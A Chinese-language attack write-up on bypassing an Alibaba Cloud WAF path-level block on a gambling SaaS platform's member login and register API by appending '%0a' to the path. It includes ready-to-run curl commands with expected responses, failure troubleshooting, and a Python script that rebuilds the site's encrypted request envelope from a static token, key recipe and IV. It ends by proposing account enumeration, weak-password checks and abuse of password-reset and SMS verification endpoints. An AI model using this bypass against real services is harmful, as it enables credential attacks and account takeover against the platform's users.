# 阿里云 PS/WAF 路径级 403 被路径尾部 %0a 绕过（/hall/api/member/*）

## 1. 原理与适用面

白标博彩 SaaS 大厅的 `/hall` API 网关前置阿里云 PS/WAF（Tengine）。WAF 配了一条**路径级**拒绝规则，对会员登录/注册族的 5 个端点固定返回 403：

- `/hall/api/member/login`
- `/hall/api/member/register`
- `/hall/api/member/check/register`
- `/hall/api/member/user/notLogin/resetPassVerify`
- （同族其余 member 前置校验端点同规则）

该规则只匹配规范化后的路径字面量，不解析尾部的 `%0a`。在路径末尾追加一个 URL 编码换行后，请求即穿过边缘层，真实抵达 gohal 业务层：响应从 13B 纯文本变成 JSON 业务码 2006 / 41002006「Parameter exception」，并逐字段回显必填项与密码规则。

**影响**：登录接口直接防护可被单字符绕过，凭据强度验证、账号枚举、短信/验证码类接口的自动化面重新暴露；边缘层给出的「已防护」是假象。

## 2. 前置条件

- 公网可达 `<api_domain>`（或大厅主域）的 `/hall` 前缀，无需任何 Cookie / 登录态。
- 请求头 `siteCode: <租户号>` 必填（值从 `/cocos/config_data.json` 解密或首页静态资源 `<bucket>-<siteCode>-ppp` 段取得）。
- `currency` / `language` / `platformType` 可选；带 `currency` 时未匹配路由返回 9B `Not Found`，不带时返回 `410099 device logged out` —— 两者都是网关兜底，用于与 2006 区分。
- 若要走业务字段校验（而非只验证绕过），需前端公开静态 `token` 与 `json_cipher` 信封密钥（见第 6 节）。

## 3. 复现步骤

### 3.1 基线：确认是路径级 WAF 拦截

```bash
API=https://<api_domain>; SITE=<siteCode>
curl -sk --path-as-is -o /dev/null -D - -X POST "$API/hall/api/member/login" \
  -H "siteCode: $SITE" -H 'Content-Type: application/json' \
  -d '{"username":"a","userpass":"b"}'
```

期望：

```
HTTP/2 403
content-type: text/plain
x-req-id: 6af4beeb_PS-FRA-047W639_36645-15168
set-cookie: acw_tc=...

403 forbidden        # 正文共 13 字节
```

`x-req-id` 中的 `_PS-<REGION>-<序号>` 段与 `acw_tc` cookie 是阿里云 PS/抗 D 的指纹。

### 3.2 绕过：路径尾部加 %0a

```bash
curl -sk --path-as-is -X POST "$API/hall/api/member/login%0a" \
  -H "siteCode: $SITE" -H 'Content-Type: application/json' \
  -d '{"username":"a","userpass":"b"}' -D -
```

期望：

```
HTTP/2 200
{"errorCode":41002006,"code":2006,"msg":"Parameter exception","time":1794425901}
```

81 字节 JSON。**注意 `code:2006` 不是"失败"，而是业务层参数校验失败——这正是穿透成功的证据。**

### 3.3 实锤：证明请求进入登录处理器而非网关兜底

网关兜底有两种固定口径，先记住它们：

| 场景 | 响应 |
|---|---|
| 路径不存在且无 currency 头 | `410099 device logged out` |
| 路径不存在且有 currency 头 | 9B `Not Found` |
| `/hall/api/member/%0a%0a` | 36B `404 Route Not Found` |
| 同域同方法正常路由 `POST /hall/api/gohal/getSysInfo` | 200 / 8178B（说明方法未被禁） |

用 `json_cipher` 信封请求 `login%0a`，后端按字段顺序逐条回显：

- 去掉 `os_type` → `os_type is a required field`
- 去掉 `username` → `Username cannot be empty`
- 去掉密码 → `Password required`
- 密码长度不在 6-16 → `password 6-16 digits support English numeric symbol input`

逐字段回显 = 已进入业务校验链，绕过成立。

### 3.4 跨主机复现清单

同一租户的 5 个 api_domain 上，`POST /hall/api/member/login%0a` 与 `POST /hall/api/member/register%0a` 全部返回 `200 + code=2006`。换租户需重新确认 `%0a` 是否同样有效（凭据/规则可能不同站点独立配置）。

## 4. 阴性对照（避免误判）

对原始路径做过以下全部变体，**一律 403**，说明绕过点唯一且不是"随机放行"：

- 15 个不同出口 IP（排除 IP 维度）
- HTTP/1.1（排除协议版本维度）
- `application/x-www-form-urlencoded` / `text/plain` / 空 body（排除内容维度和 Content-Type 维度）
- 带 `Referer` + `Origin`
- `X-Forwarded-For: 127.0.0.1`

结论：该 403 是**纯路径级**的，与来源、方法、头、体都无关。

## 5. 常见失败原因

1. **curl 没加 `--path-as-is`** —— 某些版本或中间代理会规范化/解码路径，`%0a` 被吃掉后仍 403。这是最高频的失败原因。
2. **漏带 `siteCode` 头** —— 得到 `410099 device logged out`，被误当成"绕过失败"，其实是没进租户路由。
3. **把 `2006` 当成接口报错而放弃** —— 2006/41002006 = "Parameter exception"，是业务层的参数校验，恰恰是打通了。
4. **编码写错** —— 必须是 URL 编码的 `%0a`（单个 LF），写真实换行、`%0d%0a`、`%0a%0a` 都不行；`%0a%0a` 会变成 404 Route Not Found（路径变了但没穿过规则）。
5. **走系统代理/不经直连** —— 有系统代理时加 `--noproxy '*'`，否则可能落到另一条边缘线路，看到的是另一套规则。

## 6. 走 json_cipher 信封时的加密配方（可选，仅用于业务字段级验证）

- 前端静态 token：`b2e3d672-9d88-47a7-81b4-9d7ffc62054f`（站内公开常量，可从前端 bundle 取）
- 密钥：`md5(T + md5(T))[2:18]`（16 字节 ASCII 切片），`T` = 静态 token
- IV：`5421698523412578`
- 算法：AES-128-CBC + ZeroPadding
- 请求头：`content-type: application/json`、`x-data-mode: json_cipher`、`token: <T>`、`sitecode: <siteCode>`、`currency`、`language`、`platformType`、`x-request-id: <uuid>`、`timestamp: <ms>`
- body：`{"encryptString":"<base64 密文>"}`，明文形如

```json
{"loginType":1,"webauthn":false,"networkType":"UNKNOWN","version":9,
 "domain":"https://<lobby-domain>","os_type":4,"clientType":5,
 "username":"<user>","userpass":"<pass>"}
```

```python
import base64, hashlib, json
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad

T = "b2e3d672-9d88-47a7-81b4-9d7ffc62054f"
key = hashlib.md5((T + hashlib.md5(T.encode()).hexdigest()).encode()).hexdigest()[2:18].encode()
iv  = b"5421698523412578"
body = {"loginType":1,"webauthn":False,"networkType":"UNKNOWN","version":9,
        "domain":"https://<lobby-domain>","os_type":4,"clientType":5,
        "username":"<user>","userpass":"<pass>"}
raw = json.dumps(body, separators=(",", ":")).encode()
ct  = AES.new(key, AES.MODE_CBC, iv).encrypt(pad(raw, 16))   # ZeroPadding 时改为补 \x00
print(json.dumps({"encryptString": base64.b64encode(ct).decode()}))
```

## 7. 后续可延伸的面

- 用 `login%0a` / `register%0a` 做账号枚举（观察 `Username cannot be empty` 与"用户不存在/密码错误"的差异）与弱口令校验（注意速率）。
- `resetPassVerify%0a`、`check/register%0a` 同规则，验证码/短信通道的频控与免码逻辑值得单独测。
- 结论可推广：凡见到 `x-req-id: <hex>_PS-<REGION>-...` + `acw_tc` 且某路径**只返回 13B `403 forbidden`**，第一时间试路径尾部 `%0a`、`%20`、`;`、`%2f` 等单字符变体。